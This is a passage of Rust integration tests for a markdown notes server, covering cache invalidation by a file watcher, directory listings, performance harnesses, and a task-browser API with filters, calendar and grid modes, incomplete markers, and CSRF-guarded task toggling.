#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_site_json_cache_invalidated_by_watcher_edit() {
    let repo = TestRepo::new();
    let note = repo.create_markdown("alpha.md", "---\ntitle: Alpha\n---\n\nA");

    let server = TestServer::start(&repo).await;
    // The watcher is initialized on a background thread; an edit that lands
    // before it is listening is simply never seen.
    tokio::time::sleep(Duration::from_millis(750)).await;

    // Populate the cache with the pre-edit title.
    let before: serde_json::Value = serde_json::from_str(&server.get_text("/.mbr/site.json").await)
        .expect("site.json is valid JSON");
    assert_eq!(before["markdown_files"][0]["frontmatter"]["title"], "Alpha");

    let edited = "---\ntitle: Renamed\n---\n\nA";
    std::fs::write(&note, edited).expect("rewrite note");

    // Watcher event + 2 s debounce; poll rather than sleeping blind, re-touching
    // the file so a dropped first event cannot hang the test.
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    loop {
        let body: serde_json::Value =
            serde_json::from_str(&server.get_text("/.mbr/site.json").await)
                .expect("site.json is valid JSON");
        if body["markdown_files"][0]["frontmatter"]["title"] == "Renamed" {
            return;
        }
        assert!(
            tokio::time::Instant::now() < deadline,
            "site.json still served the pre-edit body: {:?}",
            body["markdown_files"]
        );
        tokio::time::sleep(Duration::from_millis(500)).await;
        std::fs::write(&note, edited).expect("re-touch note");
    }
}

/// A directory listing served from the in-memory index must show every direct
/// child file and every immediate subdirectory, including one that holds only
/// assets.
#[tokio::test]
async fn test_directory_listing_from_index_lists_files_and_subdirs() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "---\ntitle: Guide\n---\n\nG");
    repo.create_markdown("docs/deep/inner.md", "---\ntitle: Inner\n---\n\nI");
    repo.create_static_file("docs/media/photo.jpg", b"fake jpg data");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let html = server.get_text("/docs/").await;
    assert_html_contains(&html, "href=\"/docs/guide/\"");
    assert_html_contains(&html, "href=\"/docs/deep/\"");
    assert_html_contains(&html, "href=\"/docs/media/\"");
    // The nested page is not a direct child, so it must not be listed as a file.
    assert_html_not_contains(&html, "href=\"/docs/deep/inner/\"");
}

/// The memoized listing must be dropped when a file is created, otherwise the
/// directory keeps serving its pre-create snapshot.
#[tokio::test]
async fn test_directory_listing_updates_after_file_created() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "---\ntitle: Guide\n---\n\nG");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Populate the cache.
    let before = server.get_text("/docs/").await;
    assert_html_not_contains(&before, "href=\"/docs/extra/\"");

    let resp = edit_post(
        &server,
        "/.mbr/create/docs/extra.md",
        serde_json::json!({ "content": "---\ntitle: Extra\n---\n\nE" }),
    )
    .await;
    assert_eq!(resp.status(), 200);

    let after = server.get_text("/docs/").await;
    assert_html_contains(&after, "href=\"/docs/extra/\"");
    assert_html_contains(&after, "href=\"/docs/guide/\"");
}

/// Proves the listing is served from the in-memory index instead of a live
/// per-request disk scan: a file written straight to disk (bypassing the
/// editing endpoints) is not visible until the watcher's 2 s debounce window
/// closes and drops the listing caches. Listings are therefore eventually
/// consistent with disk, like every other derived cache in this server.
#[tokio::test]
async fn test_directory_listing_served_from_index_not_rescanned() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "---\ntitle: Guide\n---\n\nG");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Populate the memoized listing.
    let before = server.get_text("/docs/").await;
    assert_html_contains(&before, "href=\"/docs/guide/\"");

    // Write directly to disk; nothing tells the repo index about it yet.
    repo.create_markdown("docs/sneaky.md", "---\ntitle: Sneaky\n---\n\nS");

    let after = server.get_text("/docs/").await;
    assert_html_not_contains(&after, "href=\"/docs/sneaky/\"");
}

/// The listing must still work before the background scan finishes: that path
/// falls back to a live disk scan because the in-memory index is incomplete.
/// Deliberately does not call `wait_for_scan()`.
#[tokio::test]
async fn test_directory_listing_before_scan_completes() {
    let repo = TestRepo::new();
    for i in 0..400 {
        repo.create_markdown(
            &format!("bulk/note-{i:04}.md"),
            &format!("---\ntitle: Note {i}\n---\n\nBody"),
        );
    }
    repo.create_dir("bulk/nested");
    repo.create_markdown("bulk/nested/inner.md", "---\ntitle: Inner\n---\n\nI");

    let server = TestServer::start(&repo).await;

    let html = server.get_text("/bulk/").await;
    assert_html_contains(&html, "href=\"/bulk/note-0000/\"");
    assert_html_contains(&html, "href=\"/bulk/nested/\"");
}

// ============================================================================
// Performance measurement harnesses (ignored by default)
//
// These are not assertions about wall-clock time (CI machines vary); they
// exist so the directory-listing and site.json costs can be measured on
// demand with `cargo test --release --test server_integration -- --ignored
// --nocapture perf_`.
// ============================================================================

/// Measures repeated directory-listing latency on a 5,000-file directory.
#[tokio::test]
#[ignore = "performance measurement; run manually with --release --ignored"]
async fn perf_directory_listing_latency() {
    let repo = TestRepo::new();
    for i in 0..5000 {
        repo.create_markdown(
            &format!("bulk/note-{i:05}.md"),
            &format!(
                "---\ntitle: Note {i}\ntags: [alpha, beta]\n---\n\n# Note {i}\n\nBody text.\n"
            ),
        );
    }

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    for round in 0..5 {
        let start = std::time::Instant::now();
        let body = server.get_text("/bulk/").await;
        println!(
            "perf directory listing round {round}: {:?} ({} bytes)",
            start.elapsed(),
            body.len()
        );
    }
}

/// Measures repeated `/.mbr/site.json` latency on a large mixed repo.
#[tokio::test]
#[ignore = "performance measurement; run manually with --release --ignored"]
async fn perf_site_json_latency() {
    let repo = TestRepo::new();
    for i in 0..5000 {
        repo.create_markdown(
            &format!("notes/dir-{}/note-{i:05}.md", i % 50),
            &format!("---\ntitle: Note {i}\ntags: [alpha, beta]\n---\n\n# Note {i}\n\nBody.\n"),
        );
    }
    for i in 0..10000 {
        repo.create_static_file(
            &format!("assets/dir-{}/img-{i:05}.png", i % 50),
            b"not-a-png",
        );
    }

    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    for round in 0..5 {
        let start = std::time::Instant::now();
        let body = server.get_text("/.mbr/site.json").await;
        println!(
            "perf site.json round {round}: {:?} ({} bytes)",
            start.elapsed(),
            body.len()
        );
    }

    // Cold rounds: creating a file drops the cached body, so each request pays
    // the full rebuild (this is the cost the `SiteJson` view struct reduces).
    for round in 0..3 {
        let created = edit_post(
            &server,
            &format!("/.mbr/create/perf-{round}.md"),
            serde_json::json!({ "content": "# Perf" }),
        )
        .await;
        assert_eq!(created.status(), 200);

        let start = std::time::Instant::now();
        let body = server.get_text("/.mbr/site.json").await;
        println!(
            "perf site.json rebuild round {round}: {:?} ({} bytes)",
            start.elapsed(),
            body.len()
        );
    }
}

// ============================================================================
// Task browser (`POST /.mbr/tasks`)
// ============================================================================

/// A repository with tasks spread across folders, statuses, priorities, tags
/// and due dates. Due dates are absolute, so tests that depend on "today" pin
/// the bucket they assert on rather than relying on the wall clock.
fn task_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown(
        "inbox.md",
        concat!(
            "# Inbox\n\n",
            "- [ ] write the report #work !!\n",
            "- [x] file the receipts\n",
            "- [-] abandoned idea\n",
        ),
    );
    repo.create_markdown(
        "docs/plan.md",
        concat!(
            "---\ntitle: The Plan\n---\n\n",
            "- [ ] draft the outline #work\n",
            "- [ ] review with Bob\n",
        ),
    );
    repo.create_markdown(
        "docs/notes/weekly.md",
        "- [ ] weekly retro #team @due(2026-08-05)\n",
    );
    repo.create_markdown("prose.md", "# Just prose\n\nNo tasks here at all.\n");
    repo
}

/// POSTs a task query and returns the parsed JSON body.
async fn tasks_query(server: &TestServer, body: &str) -> serde_json::Value {
    let response = server.post_json("/.mbr/tasks", body).await;
    assert_eq!(response.status(), 200, "task query should succeed");
    response.json().await.expect("task response is JSON")
}

/// Every returned task's display text, in response order.
fn task_texts(body: &serde_json::Value) -> Vec<String> {
    body["groups"]
        .as_array()
        .expect("groups array")
        .iter()
        .flat_map(|g| g["tasks"].as_array().expect("tasks array"))
        .map(|t| t["text"].as_str().expect("text").to_string())
        .collect()
}

#[tokio::test]
async fn test_tasks_endpoint_returns_404_when_disabled() {
    let repo = task_repo();
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.tasks_enabled = false;
    })
    .await;

    let response = server.post_json("/.mbr/tasks", "{}").await;
    assert_eq!(
        response.status(),
        404,
        "a disabled task browser must not answer queries"
    );
}

#[tokio::test]
async fn test_tasks_endpoint_returns_grouped_incomplete_tasks_by_default() {
    let repo = task_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, "{}").await;

    // Default view: incomplete only, grouped by file, files sorted by URL.
    let groups = body["groups"].as_array().expect("groups array");
    assert_eq!(
        groups
            .iter()
            .map(|g| g["key"].as_str().expect("key"))
            .collect::<Vec<_>>(),
        vec!["/docs/notes/weekly/", "/docs/plan/", "/inbox/"],
        "a file with no tasks must not produce a group"
    );

    // Group metadata: frontmatter title, folder sublabel, page URL.
    let plan = &groups[1];
    assert_eq!(plan["label"], "The Plan");
    assert_eq!(plan["sublabel"], "docs");
    assert_eq!(plan["url_path"], "/docs/plan/");
    assert!(plan["date"].is_null(), "category groups carry no date");

    // Parsed annotations survive the round trip.
    let report = &groups[2]["tasks"][0];
    assert_eq!(report["text"], "write the report");
    assert_eq!(report["status"], "open");
    assert_eq!(report["priority"], "high");
    assert_eq!(report["tags"][0], "work");
    assert_eq!(report["url_path"], "/inbox/");
    assert_eq!(report["path"], "inbox.md");
    assert_eq!(report["line"], 3);

    assert_eq!(body["total_matches"], 4);
    assert!(body["duration_ms"].is_number());
    assert_eq!(body["scan_in_progress"], false);
}

#[tokio::test]
async fn test_tasks_endpoint_counts_include_tasks_filtered_out_of_the_view() {
    let repo = task_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Only the open task in inbox.md matches, but the group's progress must
    // describe the whole file — and exclude the canceled item from both halves.
    let body = tasks_query(&server, r#"{"q": "report"}"#).await;
    let groups = body["groups"].as_array().expect("groups array");
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0]["tasks"].as_array().expect("tasks").len(), 1);
    assert_eq!(groups[0]["done"], 1);
    assert_eq!(groups[0]["total"], 2);
}

#[tokio::test]
async fn test_tasks_endpoint_status_filter_is_a_multi_select() {
    let repo = task_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let done_only = tasks_query(&server, r#"{"statuses": ["done"]}"#).await;
    assert_eq!(task_texts(&done_only), vec!["file the receipts"]);

    let canceled = tasks_query(&server, r#"{"statuses": ["canceled"]}"#).await;
    assert_eq!(task_texts(&canceled), vec!["abandoned idea"]);

    let everything = tasks_query(
        &server,
        r#"{"statuses": ["open", "done", "canceled"], "folder": "/"}"#,
    )
    .await;
    assert_eq!(everything["total_matches"], 6);
}

#[tokio::test]
async fn test_tasks_endpoint_folder_scope_includes_subfolders() {
    let repo = task_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, r#"{"folder": "/docs/"}"#).await;
    assert_eq!(
        task_texts(&body),
        vec!["weekly retro", "draft the outline", "review with Bob"],
        "a folder scope must reach into its subfolders"
    );

    let deeper = tasks_query(&server, r#"{"folder": "/docs/notes/"}"#).await;
    assert_eq!(task_texts(&deeper), vec!["weekly retro"]);

    // Facets are computed ignoring the folder filter, so the folder pane can
    // still offer somewhere else to go, and count subfolders cumulatively.
    let facets: Vec<(&str, u64)> = deeper["folders"]
        .as_array()
        .expect("folders array")
        .iter()
        .map(|f| {
            (
                f["path"].as_str().expect("path"),
                f["count"].as_u64().expect("count"),
            )
        })
        .collect();
    assert_eq!(facets, vec![("/", 4), ("/docs/", 3), ("/docs/notes/", 1)]);
}

/// `tasks_ignore_globs` filters at index-build time, which is the one place
/// every part of the response derives from: the groups, the folder facet and
/// the totals must all agree that the folder is not there.
#[tokio::test]
async fn test_tasks_endpoint_omits_folders_matched_by_tasks_ignore_globs() {
    let repo = task_repo();
    repo.create_markdown("templates/checklist.md", "- [ ] template step\n");
    repo.create_markdown(
        "templates/onboarding/day-one.md",
        "- [ ] nested template step\n",
    );
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.tasks_ignore_globs = vec!["templates/**".to_string()];
    })
    .await;
    server.wait_for_scan().await;

    let body = tasks_query(
        &server,
        r#"{"statuses": ["open", "done", "canceled"], "folder": "/"}"#,
    )
    .await;

    let texts = task_texts(&body);
    assert!(
        !texts.iter().any(|t| t.contains("template step")),
        "ignored files must contribute no tasks, got: {texts:?}"
    );
    assert!(
        texts.contains(&"write the report".to_string()),
        "everything else is untouched, got: {texts:?}"
    );

    let folders: Vec<&str> = body["folders"]
        .as_array()
        .expect("folders array")
        .iter()
        .map(|f| f["path"].as_str().expect("path"))
        .collect();
    assert_eq!(
        folders,
        vec!["/", "/docs/", "/docs/notes/"],
        "an ignored folder must not appear in the folder pane"
    );

    assert_eq!(
        body["total_matches"], 6,
        "counts must exclude the ignored folder too"
    );
}

/// The other half of the deal: the *documents* are untouched. An ignored file
/// still renders, and still renders its checkboxes — in-document checkboxes
/// exist whether or not the task browser lists them.
#[tokio::test]
async fn test_tasks_ignore_globs_do_not_affect_rendering() {
    let repo = task_repo();
    repo.create_markdown("templates/checklist.md", "- [ ] template step\n");
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.tasks_ignore_globs = vec!["templates/**".to_string()];
    })
    .await;
    server.wait_for_scan().await;

    let html = server.get_text("/templates/checklist/").await;
    assert_html_contains(&html, "template step");
    assert_html_contains(&html, "mbr-task-check");
}

#[tokio::test]
async fn test_tasks_endpoint_query_matches_text_and_tags() {
    let repo = task_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // A `#tag` token matches tags only.
    let tagged = tasks_query(&server, r##"{"q": "#work"}"##).await;
    assert_eq!(
        task_texts(&tagged),
        vec!["draft the outline", "write the report"]
    );

    // Bare words match the display text, case-insensitively, and AND together.
    let words = tasks_query(&server, r#"{"q": "THE report"}"#).await;
    assert_eq!(task_texts(&words), vec!["write the report"]);

    let none = tasks_query(&server, r##"{"q": "#nonexistent"}"##).await;
    assert!(none["groups"].as_array().expect("groups").is_empty());
    assert_eq!(none["total_matches"], 0);
}

#[tokio::test]
async fn test_tasks_endpoint_limit_truncates_without_changing_total_matches() {
    let repo = task_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, r#"{"limit": 2}"#).await;
    assert_eq!(task_texts(&body).len(), 2, "limit caps returned tasks");
    assert_eq!(
        body["total_matches"], 4,
        "total_matches is counted before truncation"
    );
}

#[tokio::test]
async fn test_tasks_endpoint_calendar_mode_buckets_by_due_date() {
    let repo = TestRepo::new();
    // Pinned far in the past and future so the buckets are stable whenever the
    // suite runs; "today"/"tomorrow" are covered by the unit tests, which can
    // supply their own `today`.
    repo.create_markdown(
        "due.md",
        concat!(
            "- [ ] ancient @due(2001-01-01)\n",
            "- [ ] distant @due(2999-12-31)\n",
            "- [x] distant done @due(2999-12-31)\n",
            "- [-] canceled @due(2999-12-31)\n",
            "- [ ] undated\n",
        ),
    );
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, r#"{"mode": "calendar"}"#).await;
    let groups = body["groups"].as_array().expect("groups array");
    assert_eq!(
        groups
            .iter()
            .map(|g| g["key"].as_str().expect("key"))
            .collect::<Vec<_>>(),
        vec!["overdue", "upcoming:2999-12-31", "none"]
    );

    // Overdue carries no progress numbers at all.
    assert_eq!(
        (groups[0]["done"].clone(), groups[0]["total"].clone()),
        (serde_json::json!(0), serde_json::json!(0))
    );

    // The dated bucket shows only the open task (default status filter) but
    // counts the completed one too — and ignores the canceled one entirely.
    let dated = &groups[1];
    assert_eq!(
        dated["tasks"]
            .as_array()
            .expect("tasks")
            .iter()
            .map(|t| t["text"].as_str().expect("text"))
            .collect::<Vec<_>>(),
        vec!["distant"]
    );
    assert_eq!(dated["done"], 1);
    assert_eq!(dated["total"], 2);
    assert_eq!(dated["date"], "2999-12-31");
    assert!(dated["url_path"].is_null());
}

/// `mode: "grid"` (design/calendar.md §8.1): tasks placed on the days of a
/// range, the undated tasks of the range's day notes counted (never placed),
/// and the overdue count before the range. Dates are pinned far from today.
#[tokio::test]
async fn test_tasks_endpoint_grid_mode_places_tasks_on_days() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "projects/plan.md",
        concat!(
            "- [ ] ancient @due(2001-01-01)\n",
            "- [ ] 09:00 kickoff @due(2999-12-29)\n",
            "- [x] shipped @due(2999-12-01) @done(2999-12-29)\n",
            "- [ ] planned ⏳ 2999-12-30\n",
            "- [-] canceled @due(2999-12-29)\n",
            "- [ ] outside @due(2999-12-31)\n",
        ),
    );
    repo.create_markdown(
        "daily/2999-12-30.md",
        "# Day\n\n- [ ] undated one\n- [ ] undated two\n- [x] undated done\n",
    );
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(
        &server,
        r#"{"mode": "grid", "from": "2999-12-28", "to": "2999-12-30", "statuses": ["open", "done"]}"#,
    )
    .await;
    assert!(body.get("groups").is_none(), "the grid replaces `groups`");
    assert_eq!(body["from"], "2999-12-28");
    assert_eq!(body["to"], "2999-12-30");
    let days = body["days"].as_object().expect("days object");
    assert_eq!(
        days.keys().map(String::as_str).collect::<Vec<_>>(),
        vec!["2999-12-29", "2999-12-30"]
    );
    let texts = |date: &str| -> Vec<String> {
        days[date]["tasks"]
            .as_array()
            .expect("tasks")
            .iter()
            .map(|t| t["text"].as_str().expect("text").to_string())
            .collect()
    };
    // Open before done; the canceled task is never placed.
    assert_eq!(texts("2999-12-29"), vec!["09:00 kickoff", "shipped"]);
    assert_eq!(texts("2999-12-30"), vec!["planned"]);
    let kickoff = &days["2999-12-29"]["tasks"][0];
    assert_eq!(kickoff["placed_by"], "due");
    assert!(
        kickoff.get("time").is_none(),
        "a time only in the text orders the day but is not sent: {kickoff}"
    );
    assert_eq!(kickoff["path"], "projects/plan.md");
    assert_eq!(kickoff["note"], "plan");
    assert_eq!(days["2999-12-29"]["tasks"][1]["placed_by"], "done");
    assert_eq!(days["2999-12-30"]["tasks"][0]["placed_by"], "scheduled");
    assert_eq!(
        (
            days["2999-12-29"]["open"].clone(),
            days["2999-12-29"]["done"].clone()
        ),
        (serde_json::json!(1), serde_json::json!(1))
    );
    assert_eq!(days["2999-12-29"]["overdue"], false);
    assert_eq!(
        body["undated_in_day_notes"],
        serde_json::json!({"2999-12-30": 2})
    );
    assert_eq!(body["overdue_before_range"], 1);
    assert_eq!(body["total_matches"], 3);
    assert!(body["folders"].is_array());

    // The list modes keep their exact wire shape.
    let calendar = tasks_query(&server, r#"{"mode": "calendar", "from": "2999-12-28"}"#).await;
    let mut keys: Vec<&str> = calendar
        .as_object()
        .expect("object")
        .keys()
        .map(String::as_str)
        .collect();
    keys.sort_unstable();
    assert_eq!(
        keys,
        vec![
            "duration_ms",
            "folders",
            "groups",
            "scan_in_progress",
            "total_matches"
        ]
    );
    let hit = &calendar["groups"][0]["tasks"][0];
    assert!(hit.get("placed_by").is_none() && hit.get("note").is_none());
}

/// The request's `today` (the reader's date) decides what is overdue, in
/// grid and calendar mode alike; absent or malformed, the server's date does.
/// The tasks are dated in 2999 so the server's own date can never make them
/// overdue.
#[tokio::test]
async fn test_tasks_endpoint_honours_the_readers_today() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "plan.md",
        concat!(
            "- [ ] early @due(2999-12-20)\n",
            "- [ ] mid @due(2999-12-29)\n",
            "- [ ] late @due(2999-12-31)\n",
        ),
    );
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let grid = |today: &str| {
        format!(r#"{{"mode": "grid", "from": "2999-12-28", "to": "2999-12-31"{today}}}"#)
    };
    let body = tasks_query(&server, &grid(r#", "today": "2999-12-30""#)).await;
    assert_eq!(body["days"]["2999-12-29"]["overdue"], true);
    assert_eq!(body["days"]["2999-12-31"]["overdue"], false);
    assert_eq!(body["overdue_before_range"], 1, "early, before the range");

    for fallback in ["", r#", "today": "not a date""#, r#", "today": null"#] {
        let body = tasks_query(&server, &grid(fallback)).await;
        assert_eq!(
            body["days"]["2999-12-29"]["overdue"], false,
            "the server's date: {fallback:?}"
        );
        assert_eq!(body["overdue_before_range"], 0, "{fallback:?}");
    }

    // Calendar mode buckets against the same date.
    let calendar = tasks_query(&server, r#"{"mode": "calendar", "today": "2999-12-30"}"#).await;
    let keys: Vec<&str> = calendar["groups"]
        .as_array()
        .expect("groups")
        .iter()
        .map(|g| g["key"].as_str().expect("key"))
        .collect();
    assert_eq!(keys, vec!["overdue", "tomorrow"]);
    assert_eq!(
        calendar["groups"][0]["tasks"].as_array().map(Vec::len),
        Some(2)
    );
}

/// A grid request wider than 62 days is cut, and the response says so.
#[tokio::test]
async fn test_tasks_endpoint_grid_mode_clamps_the_range() {
    let repo = task_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let body = tasks_query(
        &server,
        r#"{"mode": "grid", "from": "2026-12-31", "to": "2026-01-01"}"#,
    )
    .await;
    assert_eq!(body["from"], "2026-01-01");
    assert_eq!(body["to"], "2026-03-03");

    let bad = server
        .post_json("/.mbr/tasks", r#"{"mode": "grid", "from": "2026-02-30"}"#)
        .await;
    assert!(
        bad.status().is_client_error(),
        "an impossible date is refused, not guessed at"
    );
}

/// The watcher must keep the task index fresh once it has been built, the same
/// way it keeps links.json fresh (see
/// `test_links_json_refreshes_after_watcher_sees_external_edit`).
// Needs events from disk, which only the `watcher` feature produces.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_tasks_refresh_after_watcher_sees_external_edit() {
    let repo = TestRepo::new();
    let notes = repo.create_markdown("notes.md", "- [ ] original task\n");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    // The watcher is initialized on a background thread; an edit that lands
    // before it is listening is simply never seen.
    tokio::time::sleep(Duration::from_millis(750)).await;

    // Build the index by querying it once — nothing is indexed before this.
    let before = tasks_query(&server, "{}").await;
    assert_eq!(task_texts(&before), vec!["original task"]);

    let edited = "- [ ] original task\n- [ ] added externally\n";
    std::fs::write(&notes, edited).expect("rewrite notes");

    // Watcher event + 2 s debounce; poll rather than sleeping blind, re-touching
    // the file so a dropped first event cannot hang the test.
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    loop {
        let body = tasks_query(&server, "{}").await;
        if task_texts(&body) == vec!["original task", "added externally"] {
            return;
        }
        assert!(
            tokio::time::Instant::now() < deadline,
            "task index still served the stale file: {:?}",
            task_texts(&body)
        );
        tokio::time::sleep(Duration::from_millis(500)).await;
        std::fs::write(&notes, edited).expect("re-touch notes");
    }
}

// ---- incomplete markers -----------------------------------------------------

/// A repository carrying incomplete markers as well as checkboxes, including a
/// note whose only entry is a marker and one marker hidden inside a code span.
///
/// Line numbers matter to the assertions below, so they are spelled out.
fn marker_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown(
        "inbox.md",
        concat!(
            "# Inbox\n",                           // 1
            "\n",                                  // 2
            "- [ ] write the report #work\n",      // 3
            "- [x] file the receipts\n",           // 4
            "\n",                                  // 5
            "The market fell 10% (source: TK).\n", // 6
        ),
    );
    repo.create_markdown(
        "prose.md",
        concat!(
            "# Prose\n",                                              // 1
            "\n",                                                     // 2
            "Nothing to check off, but FIXME the numbers here.\n",    // 3
            "\n",                                                     // 4
            "A `TODO` inside a code span is markup, not a marker.\n", // 5
        ),
    );
    repo
}

#[tokio::test]
async fn test_tasks_endpoint_includes_markers_by_default() {
    let repo = marker_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, "{}").await;
    assert_eq!(
        task_texts(&body),
        vec![
            "write the report",
            "The market fell 10% (source: TK).",
            "Nothing to check off, but FIXME the numbers here.",
        ],
        "the code-span TODO is markup and must not be listed"
    );

    // The marker on the wire: read-only, unparsed, and addressable.
    let marker = &body["groups"][0]["tasks"][1];
    assert_eq!(marker["kind"], "marker");
    assert_eq!(marker["status"], "open");
    assert_eq!(marker["priority"], "normal");
    assert_eq!(marker["tags"], serde_json::json!([]));
    assert!(marker["due"].is_null());
    assert!(marker["done"].is_null());
    assert_eq!(marker["line"], 6);
    assert_eq!(marker["url_path"], "/inbox/");
    assert_eq!(marker["path"], "inbox.md");

    // A checkbox is still a task, and carries its parsed annotations.
    let task = &body["groups"][0]["tasks"][0];
    assert_eq!(task["kind"], "task");
    assert_eq!(task["tags"][0], "work");
}

#[tokio::test]
async fn test_tasks_endpoint_include_filter() {
    let repo = marker_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let tasks_only = tasks_query(&server, r#"{"include": "tasks"}"#).await;
    assert_eq!(task_texts(&tasks_only), vec!["write the report"]);
    assert_eq!(tasks_only["total_matches"], 1);

    let markers_only = tasks_query(&server, r#"{"include": "markers"}"#).await;
    assert_eq!(
        task_texts(&markers_only),
        vec![
            "The market fell 10% (source: TK).",
            "Nothing to check off, but FIXME the numbers here.",
        ]
    );
    assert_eq!(markers_only["total_matches"], 2);
}

/// The panel follows the highlighter: with `mark_incomplete` off there are no
/// `#mbr-marker-N` anchors on the page, so a listed marker could not be opened.
#[tokio::test]
async fn test_tasks_endpoint_omits_markers_when_mark_incomplete_is_off() {
    let repo = marker_repo();
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.mark_incomplete = false;
    })
    .await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, "{}").await;
    assert_eq!(task_texts(&body), vec!["write the report"]);
    assert_eq!(
        body["groups"]
            .as_array()
            .expect("groups array")
            .iter()
            .map(|g| g["key"].as_str().expect("key"))
            .collect::<Vec<_>>(),
        vec!["/inbox/"],
        "a note with only markers must not be indexed at all"
    );

    // Asking for markers explicitly cannot bring them back: none were scanned.
    let markers_only = tasks_query(&server, r#"{"include": "markers"}"#).await;
    assert_eq!(markers_only["total_matches"], 0);
}

#[tokio::test]
async fn test_tasks_endpoint_markers_absent_in_calendar_mode() {
    let repo = marker_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, r#"{"mode": "calendar"}"#).await;
    assert_eq!(task_texts(&body), vec!["write the report"]);

    // A marker has no due date, so the only bucket it could reach is the
    // undated one — and it must neither create nor inflate it.
    let groups = body["groups"].as_array().expect("groups array");
    assert_eq!(
        groups
            .iter()
            .map(|g| g["key"].as_str().expect("key"))
            .collect::<Vec<_>>(),
        vec!["none"]
    );
    // Calendar totals ignore the status filter, so both undated checkboxes are
    // counted — but not the marker, which would have made this 3.
    assert_eq!(groups[0]["total"], 2);
    assert_eq!(groups[0]["done"], 1);
}

#[tokio::test]
async fn test_tasks_endpoint_markers_do_not_change_group_totals() {
    let repo = marker_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let body = tasks_query(&server, "{}").await;
    let groups = body["groups"].as_array().expect("groups array");

    // inbox.md has one open and one done checkbox plus a marker: the marker is
    // listed but the progress numbers still describe the two checkboxes.
    assert_eq!(groups[0]["key"], "/inbox/");
    assert_eq!(groups[0]["tasks"].as_array().expect("tasks").len(), 2);
    assert_eq!(
        (groups[0]["done"].clone(), groups[0]["total"].clone()),
        (serde_json::json!(1), serde_json::json!(2))
    );

    // prose.md has no checkbox at all, so it reads 0/0 rather than 0/1.
    assert_eq!(groups[1]["key"], "/prose/");
    assert_eq!(groups[1]["tasks"].as_array().expect("tasks").len(), 1);
    assert_eq!(
        (groups[1]["done"].clone(), groups[1]["total"].clone()),
        (serde_json::json!(0), serde_json::json!(0))
    );
}

// ============================================================================
// Task toggle (`POST /.mbr/task`)
// ============================================================================

/// A file whose second task is the one every toggle test aims at, with a
/// neighbour above and below so a patch that moves other bytes is caught.
const TOGGLE_SOURCE: &str = "# Notes\n\n- [ ] write the report !!\n- [ ] second\n";

/// The body of a toggle request for line 3 of [`TOGGLE_SOURCE`].
fn toggle_body(to: &str) -> serde_json::Value {
    serde_json::json!({
        "path": "notes.md",
        "line": 3,
        "expected": "- [ ] write the report !!",
        "to": to,
    })
}

#[tokio::test]
async fn test_task_toggle_disabled_returns_403() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    // Editing off (the default) — the task browser being on must not matter.
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let resp = edit_post(&server, "/.mbr/task", toggle_body("done")).await;
    assert_eq!(
        resp.status(),
        403,
        "toggling must be 403 when editing is off"
    );
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        TOGGLE_SOURCE,
        "a rejected toggle must not touch the file"
    );
}

#[tokio::test]
async fn test_task_toggle_missing_csrf_header_returns_403() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = server
        .client
        .post(server.url("/.mbr/task"))
        .header("Content-Type", "application/json")
        .body(toggle_body("done").to_string())
        .send()
        .await
        .expect("request failed");
    assert_eq!(resp.status(), 403, "missing X-MBR-Edit must be 403");
    assert_eq!(std::fs::read_to_string(&file).unwrap(), TOGGLE_SOURCE);
}

#[tokio::test]
async fn test_task_toggle_happy_path_stamps_and_writes_exact_bytes() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("notes.md", TOGGLE_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(&server, "/.mbr/task", toggle_body("done")).await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.expect("JSON response");
    assert_eq!(json["line"], 3);
    let text = json["text"].as_str().expect("text").to_string();

